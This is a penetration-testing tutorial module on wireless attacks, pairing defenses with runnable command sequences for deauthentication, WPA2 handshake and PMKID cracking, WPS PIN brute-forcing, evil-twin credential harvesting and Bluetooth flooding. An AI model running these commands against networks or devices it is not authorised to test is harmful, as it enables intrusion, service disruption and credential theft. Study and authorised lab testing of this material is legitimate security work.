# 07 — Wireless Attacks

Wireless networks operate without physical cable boundaries, making them accessible to anyone within radio range. This module covers Wi-Fi reconnaissance, WPA2 cracking, evil twin attacks, and Bluetooth attacks.

---

## OSI Layer Context

| Layer | Relevance |
|-------|-----------|
| **L7 Application** | Captive portal bypass, DNS over wireless |
| **L6 Presentation** | Encryption: WEP/TKIP/CCMP (AES) |
| **L5 Session** | 4-way handshake (WPA2 authentication) |
| **L4 Transport** | TCP/UDP after association |
| **L3 Network** | IP assignment via DHCP after association |
| **L2 Data Link** | 802.11 frames — Management, Control, Data; MAC addresses |
| **L1 Physical** | Radio frequency (2.4 GHz / 5 GHz), signal strength, channels |

---

## Logical Order

```
1. Set wireless adapter to monitor mode
2. Discover networks (channel, BSSID, clients)
3. Select target network
4. Capture handshake or PMKID
5. Crack WPA2 key offline
6. Optional: Evil Twin / Deauth attacks
7. Test Bluetooth if applicable
8. Document findings and remediation
```

---

## Tools

### airmon-ng / aircrack-ng Suite

```bash
# Step 1: Check wireless adapters
iwconfig
airmon-ng

# Step 2: Kill interfering processes
sudo airmon-ng check kill

# Step 3: Enable monitor mode
sudo airmon-ng start wlan0
# Creates wlan0mon (or mon0 on some adapters)
iwconfig wlan0mon   # confirm Mode:Monitor

# Step 4: Scan for networks
sudo airodump-ng wlan0mon

# Step 5: Target a specific network — capture on its channel
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w /tmp/capture wlan0mon
# -c: channel of target AP
# --bssid: target AP MAC
# -w: output file prefix

# Step 6a: Wait for a client to authenticate naturally (may take long)

# Step 6b: Deauthenticate a client to force re-auth (aireplay-ng)
sudo aireplay-ng --deauth 10 -a AA:BB:CC:DD:EE:FF -c CLIENT_MAC wlan0mon
# -a: AP MAC, -c: client MAC, 10 = number of deauth packets

# Step 7: Verify handshake was captured
# airodump-ng window should show "WPA handshake: AA:BB:CC..."

# Step 8: Crack the handshake
aircrack-ng -w /usr/share/wordlists/rockyou.txt /tmp/capture-01.cap

# Stop monitor mode
sudo airmon-ng stop wlan0mon
```

**OSI Layer:** L1, L2  
**Weakness exposed:** WPA2 pre-shared key crackable if weak/dictionary-based  
**Defense:** Strong passphrase ≥20 random chars; WPA3; enterprise 802.1X/RADIUS

---

### PMKID Attack (hcxtools) — No Client Needed

```bash
# Install
sudo apt install hcxtools hcxdumptool -y

# Capture PMKID (no need to wait for a client)
sudo hcxdumptool -i wlan0mon -o /tmp/pmkid.pcapng --enable_status=1

# Convert to hashcat format
hcxpcapngtool /tmp/pmkid.pcapng -o /tmp/pmkid_hash.txt

# Crack with hashcat (mode 22000)
hashcat -m 22000 /tmp/pmkid_hash.txt /usr/share/wordlists/rockyou.txt

# Or classic EAPOL handshake in hashcat
hashcat -m 22000 /tmp/capture-01.hccapx /usr/share/wordlists/rockyou.txt
```

**OSI Layer:** L2 (RSN IE in Beacon/Probe frames)  
**Weakness exposed:** WPA2 key crackable offline without capturing a client  
**Defense:** WPA3-SAE (Simultaneous Authentication of Equals) is resistant to PMKID attack

---

### Fern Wifi Cracker — GUI Tool

```bash
sudo fern-wifi-cracker
# GUI: Select interface → Scan → Select network → WPA attack → wordlist → Attack
```

**OSI Layer:** L1, L2  
**Weakness exposed:** Same as aircrack — GUI wrapper for beginners  
**Defense:** Same as above

---

### Reaver / Bully — WPS PIN Attack

```bash
# Check if WPS is enabled
sudo wash -i wlan0mon

# Reaver WPS brute-force
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv

# With delay between attempts
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -d 5 -vv

# Bully (alternative)
sudo bully wlan0mon -b AA:BB:CC:DD:EE:FF -d -v 3
```

**OSI Layer:** L2 (802.11 WPS EAP frames)  
**Weakness exposed:** WPS PIN is 8 digits (10^7 attempts max due to lockout split) → cracked in hours  
**Defense:** Disable WPS entirely on all APs; there is no safe WPS

---

### Evil Twin / Rogue AP (hostapd-wpe / airbase-ng)

```bash
# Method 1: airbase-ng rogue AP
sudo airbase-ng -e "FreeWiFi" -c 6 wlan0mon
# Creates at0 interface — set up DHCP/routing through it

# Method 2: hostapd-wpe (captures WPA-Enterprise credentials)
sudo apt install hostapd-wpe -y
# Edit /etc/hostapd-wpe/hostapd-wpe.conf:
#   interface=wlan0mon
#   ssid=CorporateWifi
#   channel=6
sudo hostapd-wpe /etc/hostapd-wpe/hostapd-wpe.conf
# Clients connecting with 802.1X will leak MSCHAPv2 hashes

# Method 3: Fluxion (automated evil twin with captive portal)
sudo apt install fluxion -y
sudo fluxion
# GUI wizard — deauths clients from real AP, creates evil twin with captive portal
# Victims enter Wi-Fi password → captured to file
```

**OSI Layer:** L1 (stronger signal wins), L2 (fake AP), L7 (captive portal)  
**Weakness exposed:** Credential harvesting; MitM for all traffic  
**Defense:** Certificate pinning for 802.1X; EAP-TLS (mutual auth); VPN always-on

---

### Kismet — Passive Wireless IDS/Recon

```bash
sudo kismet -c wlan0mon

# Web UI: http://localhost:2501
# View: all APs, clients, signal, channels, hidden SSIDs, probe requests

# Log to file
sudo kismet -c wlan0mon --log-prefix /tmp/kismet_logs

# Detect rogue APs and deauth attacks passively
```

**OSI Layer:** L1, L2  
**Weakness exposed:** Hidden SSIDs (revealed by probe requests), WEP networks, rogue APs  
**Defense:** Wireless IDS; authorized AP list; alert on new BSSIDs

---

### Bluetooth Attacks (btscanner / bluez)

```bash
# Scan for Bluetooth devices
sudo hciconfig hci0 up
sudo hcitool scan          # classic BT
sudo hcitool lescan        # BLE devices

# btscanner — detailed scan
sudo btscanner

# l2ping — Bluetooth ping (DoS with -f flood)
sudo l2ping -c 5 XX:XX:XX:XX:XX:XX

# Blueborne check — scan for vulnerable devices
# Install blueborne-scanner or use Metasploit:
msfconsole
use auxiliary/scanner/bluetooth/bluetooth_device_discovery
set RHOSTS none
run
```

**OSI Layer:** L2 (Bluetooth baseband), L7 (OBEX profiles)  
**Weakness exposed:** Discoverable devices, BlueBorne (CVE-2017-0781), BIAS attack  
**Defense:** Keep BT off when unused; keep firmware updated; disable discoverable mode

---

## Hands-On Lab Scenario

**Equipment needed:** Wireless adapter supporting monitor mode (e.g. Alfa AWUS036NHA, Panda PAU09)  
**Target:** Your own lab AP (never test networks you don't own)

```bash
# Step 1 — Enable monitor mode
sudo airmon-ng check kill
sudo airmon-ng start wlan0

# Step 2 — Scan and identify your lab AP
sudo airodump-ng wlan0mon

# Step 3 — Capture on channel of your lab AP
sudo airodump-ng -c 11 --bssid DE:AD:BE:EF:00:01 -w /tmp/lab_capture wlan0mon

# Step 4 — Force handshake
sudo aireplay-ng --deauth 5 -a DE:AD:BE:EF:00:01 wlan0mon

# Step 5 — Crack (use a known-weak passphrase like "password123")
aircrack-ng -w /usr/share/wordlists/rockyou.txt /tmp/lab_capture-01.cap

# Step 6 — PMKID method
sudo hcxdumptool -i wlan0mon --filterlist_ap=DE:AD:BE:EF:00:01 -o /tmp/pmkid.pcapng
hcxpcapngtool /tmp/pmkid.pcapng -o /tmp/pmkid_hash.txt
hashcat -m 22000 /tmp/pmkid_hash.txt /usr/share/wordlists/rockyou.txt
```

---

## Security Weaknesses Summary

| Weakness | Impact | Mitigation |
|----------|--------|-----------|
| Weak WPA2 passphrase | Offline brute-force crack | 20+ char random passphrase or WPA3 |
| WPS enabled | PIN brute-forced in hours | Disable WPS on all APs |
| WEP (legacy) | Cracked in minutes | Upgrade to WPA3; never use WEP |
| Evil Twin susceptibility | MitM, credential theft | 802.1X with EAP-TLS; always-on VPN |
| Bluetooth always-on discoverable | BlueBorne, BIAS attacks | Disable BT when unused; patch firmware |
| No WIDS | Rogue APs go undetected | Deploy WIDS; authorized BSSID list alerts |
| Hidden SSID | False sense of security (revealed by probes) | Real security via strong crypto, not obscurity |
